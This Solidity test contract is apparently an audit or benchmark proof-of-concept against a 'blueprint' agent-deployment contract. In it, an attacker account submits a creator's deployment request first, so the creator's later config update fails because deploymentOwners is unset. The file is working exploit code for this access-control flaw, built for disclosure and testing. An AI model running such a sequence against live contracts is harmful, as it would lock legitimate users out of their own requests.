// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_293_L10_r1 is ExhibitHarness {
    address internal userA;
    address internal attackerB;
    bytes32 internal constant P1 = keccak256("project-one");
    bytes32 internal constant P2 = keccak256("project-two");
    string internal constant PROPOSAL = "proposal";
    string internal constant URL = "https://example.com";

    function exploit() internal override {
        userA = vm.addr(0xA11CE1);
        attackerB = vm.addr(0xB0B);
        _attacker(attackerB);
        _impact("token_decimals", 18);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);

        (bytes32 p1, bytes32 r1) = _createOwnedRequest();
        (bytes32 p2, bytes32 r2) = _createVulnerableRequest();

        bytes memory data1 = abi.encodeWithSelector(
            blueprint.updateWorkerDeploymentConfig.selector, address(mockToken), p1, r1, "config-one"
        );
        vm.prank(userA);
        bool okBefore = _probe("updateConfig", address(blueprint), data1);
        assertTrue(okBefore, "baseline update should succeed");

        // attacker B picks up the vulnerable request (state-changing call between probes)
        vm.prank(attackerB);
        blueprint.submitDeploymentRequest(p2, r2);

        bytes memory data2 = abi.encodeWithSelector(
            blueprint.updateWorkerDeploymentConfig.selector, address(mockToken), p2, r2, "config-two"
        );
        vm.prank(userA);
        bool okAfter = _probe("updateConfig", address(blueprint), data2);
        assertFalse(okAfter, "creator update should fail because deploymentOwners is unset");
    }

    function _createOwnedRequest() private returns (bytes32 projectId, bytes32 requestID) {
        projectId = P1;
        vm.prank(userA);
        requestID = blueprint.createAgentWithToken(projectId, PROPOSAL, address(0), URL, address(mockToken));
        vm.prank(attackerB);
        blueprint.submitDeploymentRequest(projectId, requestID);
    }

    function _createVulnerableRequest() private returns (bytes32 projectId, bytes32 requestID) {
        projectId = P2;
        vm.prank(userA);
        requestID = blueprint.createProjectIDAndDeploymentRequest(projectId, PROPOSAL, URL);
    }
}
